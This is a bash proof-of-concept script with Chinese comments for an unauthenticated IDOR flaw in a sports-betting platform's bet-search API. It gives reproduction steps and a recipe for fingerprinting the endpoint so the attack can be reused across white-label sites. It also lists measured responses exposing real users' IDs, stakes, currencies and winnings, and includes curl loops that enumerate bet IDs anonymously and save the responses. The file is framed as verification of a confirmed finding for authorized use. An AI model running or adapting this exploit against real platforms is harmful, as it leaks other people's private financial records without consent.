#!/usr/bin/env bash
# =============================================================================
# platform 系博彩平台 GET /api/v2/bet/search-by-id 免鉴权读取任意用户注单（IDOR）
# 来源：task#164 / finding_id=689（finding_checks.verdict=verified, findings.status=confirmed）
# 适用：platform 系自研博彩平台体育前端域（白标形态 platform.<brand>.<tld>）
# =============================================================================
#
# 【复现步骤（照着做）】
#   1) 定位接口：抓体育前端 JS chunk，grep searchByIdBetHistory 得路径与参数名 idQuery
#   2) 跑基线：GET /api/v1/<random>_nonexistent_404probe  → 记 66B/code:404 兜底体积
#   3) 主验证：GET /api/v2/bet/search-by-id?idQuery=1      → 200/~2.6KB，body 含他人 userId
#   4) 枚举证：换 2/3/1000                                  → 不同 userId，长度随内容变化
#   5) 跨身份证：匿名 vs 自有 Bearer 同 idQuery 取 md5      → 完全一致 = 与身份无关（关键）
#   6) 边界证：ABC/-1 → 400 positive digit；0 → 60B 404；999999999 → 194B 空 bets
#   三条判据全中 → IDOR 成立；任一证伪条件触发 → 不成立
#
# 【漏洞原理】
#   GET /api/v2/bet/search-by-id?idQuery=<自增注单号>
#   - 完全免鉴权（无需 Authorization / Cookie / Referer）
#   - 不做归属过滤：按全局自增注单号即可读任意用户的完整注单
#   - 返回字段：userId / amount / fullAmount / currency / win / value /
#               taxesData（税务与派彩）/ details[].odds（赛事盘口）
#   - 响应与请求者身份无关（匿名与登录态逐字节相同）
#
# 【接口定位指纹（换站复用）】
#   在体育前端远端 JS chunk 中 grep searchByIdBetHistory：
#     searchByIdBetHistory(e){
#       let t=JSON.parse(JSON.stringify(e));
#       return t.lang=this.dependencies.getBaseLanguage(),
#              this.dependencies.transport.get("api/v2/bet/search-by-id",t)
#     }
#   调用点：er.searchByIdBetHistory({idQuery: s.reference})
#   → 对象原样透传成 query，故线上参数名是 idQuery（不是 id/betId/orderId）
#
# 【实测数据矩阵（2026-11-09，curl --noproxy '*' 直连，零凭据）】
#   idQuery    状态/长度        userId    金额     币种   赔率
#   1          200 / 2620B      194529    0.1      EUR    2.0300
#   2          200 / 4904B      171       1.0      EUR    1.7700
#   3          200 / 2779B      171       3.71     EUR    2.3900
#   1000       200 / 2901B      237313    120.0    BRL    1.8400 (win=120.0)
#
# 【参数边界（证明可脚本化顺序枚举）】
#   ABC / -1      → 200 / 157B {"status":"fail","code":400,"data":{"idQuery":
#                    "This value should be positive digit."}}   ← 只约束正整数，无上限
#   0 / 空        → 200 / 60B  {"code":404,"message":"Not found"}  ← 结构化 404
#   999999999     → 200 / 194B {"code":200,"data":{"bets":{"bets":[],...}}} ← 越界空结构
#   未路由路径     → 200 / 66B  {"status":"error",...,"code":404}   ← 路由兜底基线
#   （66B 兜底 ≠ 60B 结构化 404 ≠ 2.6KB 命中；三者字节数可区分，避免 SPA 回落误报）
#
# 【成立判据（三条同时满足）】
#   1) 匿名 GET ?idQuery=1 → 200 且 data.bets.bets 非空，含 userId/amount/currency/win/taxesData
#   2) 不同 idQuery 命中不同 userId，响应字节数随注单内容变化
#   3) 同一 idQuery 的匿名响应 与 带自有会话(Bearer)响应 md5 完全一致（实测 ad27926c35ef…）
#
# 【证伪条件（出现任一即不成立）】
#   - 匿名返回鉴权墙（如 274B / apiErrorCode:32）
#   - 登录态只返回本人注单（内容随身份变化）
#   - idQuery 仅接受当前用户自己的注单 id
#
# 【失败常见原因】
#   - 走本地 HTTP 代理 → 打到别的边缘/风控页：必须 --noproxy '*'
#   - 漏 Accept: application/json → 可能拿到 HTML / SPA 外壳
#   - 域名用错（平台有多个白标前端域，接口只在 platform 前端域上）
#   - 把 66B {"code":404} 当成真实 handler 的 404（那是未路由兜底）
#   - 前端更新后接口改名/改参 → 重新 grep 体育 chunk 的 searchByIdBetHistory
#
# 【同族接口差异】
#   GET /api/v2/bet/history      → 需鉴权、只回本人注单（不可与本条互相替代）
#   GET /api/v2/bet/search-by-id → 本条：不鉴权 + 不过滤归属
#
# 【用法】
#   bash bet_search_by_id_unauth_idor.sh
#   BASE=https://platform.example.com bash bet_search_by_id_unauth_idor.sh
#   SELF_JWT='<自有账号 JWT>' bash bet_search_by_id_unauth_idor.sh   # 追加跨身份一致性对照
#   SLEEP=3 OUT=./out bash bet_search_by_id_unauth_idor.sh
#
# 【注意】只读 GET 验证；枚举须控速（SLEEP>=1.5s）并设上限；仅授权范围内使用。
# =============================================================================

set -u

BASE="${BASE:-https://platform.example.com}"   # ← 换成目标 platform 前端域
UA="${UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36}"
SLEEP="${SLEEP:-2}"
OUT="${OUT:-./bet_idor_out}"
SELF_JWT="${SELF_JWT:-}"

mkdir -p "$OUT"

req() { # $1=path  $2=outfile
  curl -sS --noproxy '*' -A "$UA" -H 'Accept: application/json' \
       -o "$2" -w '%{http_code} %{size_download}' \
       "$BASE$1"
}

echo "== [0] target = $BASE"

echo
echo "== [1] 路由真实性基线（未路由路径应回 200/66B code:404 兜底）"
code_size=$(req "/api/v1/artexzzq_nonexistent_404probe" "$OUT/probe404.json")
echo "   $code_size  ->  $(head -c 200 "$OUT/probe404.json")"

echo
echo "== [2] 主验证：匿名读取他人注单"
for id in 1 2 3 1000; do
  res=$(req "/api/v2/bet/search-by-id?idQuery=$id" "$OUT/anon_bet_$id.json")
  echo "   idQuery=$id  [$res]"
  grep -o '"userId":[0-9]*' "$OUT/anon_bet_$id.json" 2>/dev/null | head -3 | sed 's/^/       /'
  grep -o '"amount":[0-9.]*' "$OUT/anon_bet_$id.json" 2>/dev/null | head -1 | sed 's/^/       /'
  grep -o '"currency":"[A-Z]*"' "$OUT/anon_bet_$id.json" 2>/dev/null | head -1 | sed 's/^/       /'
  grep -o '"odds":"[0-9.]*"' "$OUT/anon_bet_$id.json" 2>/dev/null | head -1 | sed 's/^/       /'
  sleep "$SLEEP"
done

echo
echo "== [3] 跨身份一致性（匿名 vs 自有会话，md5 应完全相同）"
if [ -n "$SELF_JWT" ]; then
  curl -sS --noproxy '*' -A "$UA" -H 'Accept: application/json' \
       -H "Authorization: Bearer $SELF_JWT" \
       -o "$OUT/auth_bet_1.json" \
       "$BASE/api/v2/bet/search-by-id?idQuery=1"
  echo "   anon md5 = $(md5sum "$OUT/anon_bet_1.json" | awk '{print $1}')"
  echo "   auth md5 = $(md5sum "$OUT/auth_bet_1.json" | awk '{print $1}')"
  echo "   （相同 => 响应与请求者身份无关，IDOR 成立；不同 => 需重判）"
else
  echo "   跳过（未设置 SELF_JWT）"
fi

echo
echo "== [4] 参数边界（正整数约束 / 空结构 / 结构化 404）"
for q in ABC -1 0 999999999; do
  res=$(req "/api/v2/bet/search-by-id?idQuery=$q" "$OUT/edge_$(echo "$q" | tr -cd 'A-Za-z0-9_-').json")
  echo "   idQuery=$q  [$res]"
  echo "       $(head -c 200 "$OUT/edge_$(echo "$q" | tr -cd 'A-Za-z0-9_-').json")"
  sleep "$SLEEP"
done

echo
echo "== 判据（三条同时满足即成立）"
echo "   1) 匿名 GET ?idQuery=1 返回 200 且 data.bets.bets[].userId 非本人、含 amount/currency/win/taxesData"
echo "   2) 不同 idQuery 命中不同 userId，响应字节数随注单内容变化"
echo "   3) 同一 idQuery 的匿名响应与带自有会话响应 md5 完全一致"
echo
echo "产物目录：$OUT"